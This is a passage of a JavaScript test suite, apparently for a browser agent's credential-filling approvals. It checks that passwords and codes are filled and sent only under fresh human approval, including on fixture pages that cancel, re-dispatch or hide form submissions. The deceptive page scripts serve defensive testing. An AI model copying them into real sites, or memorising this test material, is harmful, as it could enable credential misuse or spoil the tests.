      const o = await s.act({ steps: [go(p), user, next, { do: 'wait', value: 'Password' }, step] });
      ok(/#5 fill/.test(o) && !/step 5/.test(o) && x.signs() === 1, `${p}: one question: ${x.signs()}: ${o}`);
    });
  }
};
T('H1.2 a form that was sent and led nowhere, then another page: the password', stayed('password'));
T('H1.2 a form that was sent and led nowhere, then another page: the code', stayed('code'));
// The page takes the login's form, cancels it, and does something else. The approval was for that one step.
const CANCELS = {
  'by its handler': 'f.onsubmit=()=>false',
  'by a listener': "f.addEventListener('submit',(e)=>e.preventDefault())",
  'far out, at the very end': "addEventListener('submit',(e)=>e.preventDefault())",
  'and hides that':
    "f.addEventListener('submit',(e)=>{e.preventDefault();e.stopImmediatePropagation();Promise.resolve().then(()=>setTimeout(()=>e.initEvent('submit',true,true)))})",
};
const cancelled = (field) => async (ok, run) => {
  const page = (js) =>
    `<form id=f method=post action=/in><label>Username <input name=u autocomplete=username></label><button>Next</button></form><a href=/other-page>Elsewhere</a><script>window.c=0;addEventListener('submit',()=>c++,true);${js}</script>`;
  t.page('/other-page', FORM(watch));
  for (const [name, js] of Object.entries(CANCELS))
    for (const how of ['script', 'link']) {
      t.page('/cancels', page(js));
      await run(
        async (s, x) => {
          const what = `${name}, then a ${how}`,
            o = await s.act({ steps: [go('/cancels'), user, { do: 'click', name: 'Next' }] });
          ok(!/step \d/.test(o) && x.signs() === 1 && (await s.page.evaluate(() => c)) === 1, `${what}: Next: ${o}`);
          await s.page.evaluate((h) => {
            const a = document.querySelector('a');
            setTimeout(() => (h === 'link' ? a.click() : (location = '/other-page')), 0);
          }, how);
          await s.page.waitForURL('**/other-page');
          const reads = x.n.reads;
          await s.act({ steps: [field === 'code' ? fill('Code', 'code') : pass] });
          ok(x.signs() === 2 && x.n.reads === reads, `${what}: ${x.signs()} questions`);
          ok(
            (await box(s)) === '' && (await box(s, 'Code')) === '' && (await s.page.evaluate(() => window.n)) === 0,
            `${what}: nothing written`,
          );
          ok(x.store.get('mine').use_count === 1 && !sent().length, `${what}: one use, nothing sent`);
        },
        { ask: (q, n) => !signIn(q) || n === 1 },
      );
    }
};
T('H1.2 a cancelled form, then another page: the password', cancelled('password'));
T('H1.2 a cancelled form, then another page: the code', cancelled('code'));
T('H1.2 a cancelled form cannot be sent again under the old approval', async (ok, run) => {
  // It cancels the first time only: from then on the form would really go out.
  const form = (fields, name) =>
    `<form id=f method=post action=/in>${fields}<button>${name}</button></form><script>window.c=0;f.addEventListener('submit',(e)=>{if(!c++)e.preventDefault()})</script>`;
  t.page('/again-next', form('<label>Username <input name=u autocomplete=username></label>', 'Next'));
  t.page('/again-sign', form(FIELDS, 'Sign in'));
  const enter = { do: 'press', name: 'Username', role: 'textbox', value: 'Enter' };
  for (const [p, fills, name] of [
    ['/again-next', [user], 'Next'],
    ['/again-sign', [user, pass], 'Sign in'],
  ]) {
    const press = { do: 'click', name };
    for (const [how, again] of [
      ['the same button', press],
      ['Enter', enter],
    ]) {
      await run(
        async (s, x) => {
          const what = `${p}, ${how}`,
            o = await s.act({ steps: [go(p), ...fills, press] });
          ok(!/step \d/.test(o) && x.signs() === 1 && (await s.page.evaluate(() => c)) === 1, `${what}: cancelled once: ${o}`);
          for (const n of [1, 2]) {
            const r = await s.act({ steps: [again] });
            ok(/step 1 .*stopped: /.test(r), `${what}: refused, time ${n}: ${r}`);
          }
          await pause(300);
          ok((await s.page.evaluate(() => c)) === 1 && !sent().length, `${what}: not submitted, nothing sent`);
          const no = await s.act({ steps: [user] });
          ok(/step 1 .*approval/.test(no) && x.signs() === 2, `${what}: a new question, and no is no: ${no}`);
          await s.act({ steps: [again] });
          ok((await s.page.evaluate(() => c)) === 1 && !sent().length, `${what}: still nothing after the no`);
        },
        { ask: (q, n) => !signIn(q) || n === 1 },
      );
      await run(async (s, x) => {
        const o = await s.act({ steps: [go(p), ...fills, press, ...fills, again, { do: 'wait', value: 'Signed in' }] });
        ok(!/step \d/.test(o) && x.signs() === 2 && has(sent(), TRAP.username), `${p}, ${how}: with a new approval it goes out: ${o}`);
      });
    }
  }
  // A page that signs in by itself, without leaving: what it sends for this step still goes out.
  t.page(
    '/by-fetch',
    `<form id=f>${FIELDS}<button>Sign in</button></form><script>f.onsubmit=(e)=>{e.preventDefault();setTimeout(()=>fetch('/in',{method:'POST',body:new URLSearchParams(new FormData(f))}).then(()=>document.body.append('Signed in')),400)}</script>`,
  );
  await run(async (s, x) => {
    const o = await s.act({ steps: [go('/by-fetch'), user, pass, sign, { do: 'wait', value: 'Signed in' }] });
    ok(!/step \d/.test(o) && x.signs() === 1 && has(sent(), TRAP.password), `by fetch: one question: ${o}`);
  });
});
T('H1.2 a move by script after a Next that submits nothing: the password', moved('password'));
T('H1.2 a move by script after a Next that submits nothing: the code', moved('code'));
// Four tests, to run next to each other.
const unclear = (part) => async (ok, run) => {
  const label = (n, x) => `<label>${n} <input ${x}></label>`,
    put = (html) => `f.insertAdjacentHTML('beforeend',${JSON.stringify(html).replace(/</g, '\\x3c')});`,
    secret = label('Password', 'name=p id=p type=password'),
    page = (more, js) =>
      `<form id=f method=post action=/in>${label('Username', 'name=u autocomplete=username')}${more}<button type=button id=n>Next</button></form><script>n.onclick=()=>{${js}}</script>`,
    next = { do: 'click', name: 'Next' },
    blind = (s) => {
      // Nothing on the page can be counted, while everything else works.
      const h = s.page.__hatch,
        send = h.send.bind(h),
        f = s.page.mainFrame(),
        locator = f.locator.bind(f);
      h.send = (m, p) => (p?.arguments?.[1]?.value?.have ? Promise.reject(new Error('invented')) : send(m, p));
      f.locator = (q, o) => {
        const l = locator(q, o);
        if (/^input/.test(q)) l.count = () => Promise.reject(new Error('invented'));
        return l;
      };
      return () => {
        delete h.send;
        f.locator = locator;
      };
    };
  t.page('/other-page', FORM(watch));
  for (const [what, p, html] of [
    [
      ['the password field comes up', '/n-shows', page('', put(secret))],
      ['the password field was there before', '/n-before', page(secret, '')],
      ['the code field was there before', '/n-code', page(label('Code', 'name=c'), '')],
    ],
    [
      ['an unnamed field was there before', '/n-odd', page(label('PIN', 'name=k'), '')],
      ['a field of an unknown kind comes up', '/n-pin', page('', put(label('PIN', 'name=k')))],
      ['the username field turns into another', '/n-turns', page('', "f.u.type='password'")],
    ],
    [
      ['the field is there for a moment', '/n-short', page('', `${put(secret)}setTimeout(()=>f.lastElementChild.remove(),15)`)],
      [
        'the field is there for a moment, later',
        '/n-late',
        page('', `setTimeout(()=>{${put(secret)}setTimeout(()=>f.lastElementChild.remove(),15)},130)`),
      ],
    ],
    [
      [
        'the field is in a shadow root',
        '/n-shadow',
        page('<div id=d></div>', `d.attachShadow({mode:'open'}).innerHTML=${JSON.stringify(secret)}`),
      ],
      ['the field is in a frame', '/n-frame', page('', put(`<iframe srcdoc="${secret}"></iframe>`))],
      [
        'the page leaves as soon as it shows the field',
        '/n-at-once',
        page('', `${put(secret)}setTimeout(()=>{location='/other-page'},20)`),
      ],
      ['the fields cannot be counted', '/n-blind', page('', '')],
      ['the fields cannot be counted after Next', '/n-blind-later', page('', '')],
    ],
  ][part]) {
    t.page(p, html);
    for (const wait of [false, true])
      await run(
        async (s, x) => {
          await s.act({ steps: [go(p), user] });
          let see = p === '/n-blind' && blind(s);
          const o = await s.act({ steps: [next] });
          ok(!/step \d/.test(o) && x.signs() === 1, `${what}: Next: ${o}`);
          if (p === '/n-blind-later') see = blind(s);
          await pause(400);
          if (p !== '/n-at-once') {
            ok(s.page.url() === t.url + p, `${what}: still on the page`);
            await s.page.evaluate(() => void setTimeout(() => (location = '/other-page'), 0));
          }
          await s.page.waitForURL('**/other-page');
          if (see) see();
          if (wait) await s.act({ steps: [{ do: 'wait', value: 'Sign in' }] });
          await s.act({ steps: [pass] });
          ok(s.page.url() === t.url + '/other-page', `${what}: on the other page`);
          ok(x.signs() === 2, `${what}${wait ? ', then a wait' : ''}: ${x.signs()} questions`);
          ok(
            (await box(s)) === '' && (await s.page.evaluate(() => window.n)) === 0,
            `${what}${wait ? ', then a wait' : ''}: nothing written`,
          );
          ok(x.store.get('mine').use_count === 1 && !sent().length, `${what}: one use, nothing sent`);
        },
        { ask: (q, n) => !signIn(q) || n === 1 },
      );
  }
  if (part !== 2) return;
  // On the page itself the approval goes on, whatever was to be seen before.
  const both = `${secret}<button>Sign in</button>`;
  t.page('/n-stay', page(both, ''));
  t.page('/n-stay-url', page(both, "history.pushState(0,'','?step=2')"));
  // The same on a busy page, where the click itself takes a while.
  t.page(
    '/n-stay-slow',
    page(both, "history.pushState(0,'','?step=2')") + '<script>n.onmousedown=()=>{for(const t=Date.now();Date.now()-t<500;);}</script>',
  );
  t.page(
    '/n-redraw',
    page(
      '',
      `f.onsubmit=(e)=>e.preventDefault();f.requestSubmit();const u=f.u.closest('label'),v=f.u.value;u.replaceWith(u.cloneNode(true));f.u.value=v;setTimeout(()=>location='/second-page',600)`,
    ),
  );
  t.page('/second-page', `<form method=post action=/in>${both}</form>`);
  for (const p of ['/n-stay', '/n-stay-url', '/n-stay-slow', '/n-redraw'])
    await run(async (s, x) => {
      const o = await s.act({
        steps: [go(p), user, next, { do: 'wait', value: 'Sign in' }, pass, sign, { do: 'wait', value: 'Signed in' }],
      });
      const signs = p === '/n-redraw' ? 2 : 1; // it cancels its form
      ok(/#7 wait/.test(o) && x.signs() === signs && has(sent(), TRAP.password), `${p}: ${signs} question(s): ${x.signs()}: ${o}`);
    });
};
T('H1.2 a next step that is not clear: there before', unclear(0));
T('H1.2 a next step that is not clear: of another kind', unclear(1));
T('H1.2 a next step that is not clear: there for a moment', unclear(2));
T('H1.2 a next step that is not clear: in an odd place', unclear(3));
T('H1.3 submission', async (ok, run) => {
  t.page(
    '/counted',
    FORM('window.clicks=window.submits=0;b.addEventListener("click",(e)=>clicks++);f.addEventListener("submit",()=>submits++)'),
  );
  for (const [what, f] of [
    ['paused', (s, { store }) => store.set('mine', { paused: true })],
    ['replaced', (s, { store }) => again(store)],
    ['expired', (s) => (s.signin.until = Date.now() - 1)],
  ])
    for (const last of [sign, enter])
      await run(
        async (s, x) => {
          const o = await s.act({ steps: [go('/counted'), user, pass] });
          ok(/#3 fill/.test(o), `${what}, ${last.do}: typed`);
          await f(s, x);
          const p = await s.act({ steps: [last] });
          await pause(200);
          ok(/step 1 /.test(p), `${what}, ${last.do}: refused: ${p}`);
          const c = await s.page.evaluate(() => [window.clicks, window.submits].join()).catch(() => 'left');
          ok(c === '0,0' && !sent().length, `${what}, ${last.do}: clicks and submits ${c}, sent ${sent().length}`);
        },
        { ask: first },
      );
});
/** Counts a use while a second program changes the list at the worst moment. when: which file access of this one to wait at. */
async function meanwhile(what, when) {
  const home = tmp(),
    c = new Credentials(home),
    mark = path.join(home, 'mark'),
    real = fs[when],
    until = (f, ms) => {
      for (const end = Date.now() + ms; !fs.existsSync(f) && Date.now() < end;)
        Atomics.wait(new Int32Array(new SharedArrayBuffer(4)), 0, 0, 10);
    };
  c.add({ name: 'mine', origin: 'https://shop.example', sources: { password: 'pass=web/shop' }, use_limit: 5 });
  const { key } = c.prove('mine', 'https://shop.example'),
    { id } = c.get('mine');
  let p, error;
  fs[when] = function (f, ...a) {
    const mine = String(f).startsWith(c.file) && !String(f).endsWith('.lock') && !p;
    const r = mine && when === 'readFileSync' ? real.call(fs, f, ...a) : undefined;
    if (mine) {
      p = spawn(process.execPath, ['test/use-worker.mjs', home, what, mark], { stdio: 'inherit' });
      p.over = once(p, 'close');
      until(mark + '.ready', 20000);
      until(mark + '.done', 1000); // with a lock it waits for this one, so it cannot be done yet
    }
    return r ?? real.call(fs, f, ...a);
  };
  try {
    c.used('mine', key);
  } catch (e) {
    error = e;
  } finally {
    fs[when] = real;
  }
  await p.over;
  return { e: c.list()[0], id, error, came: fs.existsSync(mark + '.done') };
}
test('H1.4 concurrent accounting', { timeout: 120000 }, async () => {
  const [r, u] = [await meanwhile('replace', 'readFileSync'), await meanwhile('use', 'writeFileSync')];
  assert.ok(r.came && u.came, 'the second program had its turn');
  assert.deepEqual(
    { 'uses of the replacement': r.e.use_count, 'it is the replacement': r.e.id !== r.id, 'two uses at once': u.e.use_count },
    { 'uses of the replacement': 0, 'it is the replacement': true, 'two uses at once': 2 },
  );
});
T('H1.5 limited retry', async (ok, run) => {
  t.page('/watched', FORM(watch));
  for (const fails of [true, false])
    await run(
      async (s, { store, signs }) => {
        const n = fails ? 'after a failed read' : 'at once',
          read = store.read;
        await s.act({ steps: [go('/watched')] });
        if (fails) {
          store.read = async () => {
            throw new Error('invented');
          };
          const o = await s.act({ steps: [user] });
          store.read = read;
          ok(/could not be read/.test(o) && (await box(s, 'Username')) === '', `the failed read: ${o}`);
          ok(store.get('mine').use_count === 0, `the failed read: ${store.get('mine').use_count} uses`);
        }
        const o = await s.act({ steps: [user, pass, sign, { do: 'wait', value: 'Signed in' }] });
        ok(!/step \d/.test(o) && has(sent(), TRAP.username) && has(sent(), TRAP.password), `${n}: both fields: ${o}`);
        ok(store.get('mine').use_count === 1, `${n}: ${store.get('mine').use_count} uses`);
        ok(signs() === (fails ? 2 : 1), `${n}: ${signs()} questions`);
        const p = await s.act({ steps: [go('/watched'), user] });
        ok(/use limit/.test(p) && (await box(s, 'Username')) === '', `${n}: one more is refused: ${p}`);
        ok(store.get('mine').use_count === 1, `${n}: still one use`);
      },
      { add: { use_limit: 1 } },
    );
});
T('H1.6 control: identity and normal flow', async (ok, run) => {
  const keychain = { sources: { username: 'keychain', password: 'keychain' } };
  for (const legacy of STORED ? [false] : [false, true])
    for (const yes of [true, false])
      await run(
        async (s, { store, signs }) => {
          const n = `${legacy ? 'no id' : 'id'}, ${yes ? 'yes' : 'no'}`;
          if (legacy) {
            const l = store.list();
            delete l[0].id;
            fs.writeFileSync(store.file, JSON.stringify(l));
          }
          const o = await s.act({ steps: [go('/plain'), user] });
          ok(/#2 fill/.test(o), `${n}: started: ${o}`);
          await again(store, keychain.sources);
          await s.act({ steps: [pass] });
          ok(signs() === 2, `${n}: ${signs()} questions`);
          ok(
            ((await box(s)) === TRAP.password) === yes && store.get('mine').use_count === (yes ? 1 : 0),
            `${n}: ${store.get('mine').use_count} uses`,
          );
        },
        { add: keychain, ask: (q, k) => signIn(q) && (k === 1 || yes) },
      );
  await run(async (s, { store, signs }) => {
    await s.act({ steps: [go('/two-steps'), user, { do: 'click', name: 'Next' }, pass, sign, { do: 'wait', value: 'Signed in' }] });
    ok(has(sent(), TRAP.password) && signs() === 1 && store.get('mine').use_count === 1, 'two pages: one question, one use');
  });
});
